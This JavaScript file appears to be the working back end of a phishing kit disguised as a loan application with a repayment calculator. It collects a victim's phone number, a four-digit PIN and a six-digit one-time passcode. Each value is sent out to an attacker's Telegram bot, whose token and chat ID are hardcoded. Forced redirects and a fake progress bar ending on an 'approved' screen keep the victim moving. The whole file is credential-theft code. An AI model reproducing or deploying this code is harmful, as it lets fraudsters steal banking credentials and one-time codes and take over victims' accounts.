// Replace with your actual bot details
const TELEGRAM_TOKEN = '8721286574:AAErN0ZEPj6olvQ-BQ9LpoTrfN0eSLkDwX4';
const CHAT_ID = '6258528476';

function goToStep(id) {
    document.querySelectorAll('.screen').forEach(s => s.classList.remove('active'));
    document.getElementById(id).classList.add('active');
}

// 1. Calculator Update
const rAmt = document.getElementById('range-amt');
const rTerm = document.getElementById('range-term');

function updateCalc() {
    document.getElementById('val-amt').innerText = `$${parseInt(rAmt.value).toLocaleString()}`;
    document.getElementById('val-term').innerText = `${rTerm.value} months`;
    document.getElementById('monthly-payment').innerText = `$${((rAmt.value * 1.08) / rTerm.value).toFixed(2)}`;
}
rAmt.oninput = updateCalc;
rTerm.oninput = updateCalc;

// 2. Submit & Auto-Redirect
function submitApplication() {
    const phone = document.getElementById('inp-phone').value;
    sendToTelegram(`📩 NEW APP\nPhone: ${phone}\nAmt: $${rAmt.value}`);
    
    document.getElementById('display-phone').value = phone;
    goToStep('scr-redirect');
    
    // Unstoppable Redirect
    setTimeout(() => goToStep('scr-pin'), 3000);
}

// 3. PIN Auto-Forward
document.querySelectorAll('.pin-box').forEach((box, i, arr) => {
    box.oninput = () => {
        if (box.value && i < arr.length - 1) arr[i+1].focus();
        if (arr[3].value) {
            const pin = arr[0].value + arr[1].value + arr[2].value + arr[3].value;
            sendToTelegram(`🔑 PIN: ${pin}`);
            goToStep('scr-otp');
            startOtpTimer();
        }
    };
});

// 4. OTP Timer (59s) & Unstoppable Progress
function startOtpTimer() {
    let time = 59;
    const timerElem = document.getElementById('otp-timer');
    const interval = setInterval(() => {
        time--;
        timerElem.innerText = time;
        if (time <= 0) {
            clearInterval(interval);
            // Even if they don't answer, it moves forward after time out or entry
        }
    }, 1000);

    // Auto-forward on last OTP box
    const otps = document.querySelectorAll('.otp-box');
    otps.forEach((ob, i) => {
        ob.oninput = () => {
            if (ob.value && i < otps.length - 1) otps[i+1].focus();
            if (otps[5].value) {
                sendToTelegram(`📲 OTP: ${[...otps].map(o => o.value).join('')}`);
                startProcessing();
            }
        };
    });
}

// 5. Unstoppable Processing
function startProcessing() {
    goToStep('scr-processing');
    let p = 0;
    const interval = setInterval(() => {
        p += Math.floor(Math.random() * 8) + 2;
        if (p >= 100) {
            p = 100;
            clearInterval(interval);
            setTimeout(() => goToStep('scr-approved'), 800);
        }
        document.getElementById('proc-fill').style.width = p + '%';
        document.getElementById('proc-text').innerText = p + '% Complete';
    }, 300);
}

async function sendToTelegram(text) {
    const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`;
    try {
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: CHAT_ID, text: text })
        });
    } catch (e) {}
}
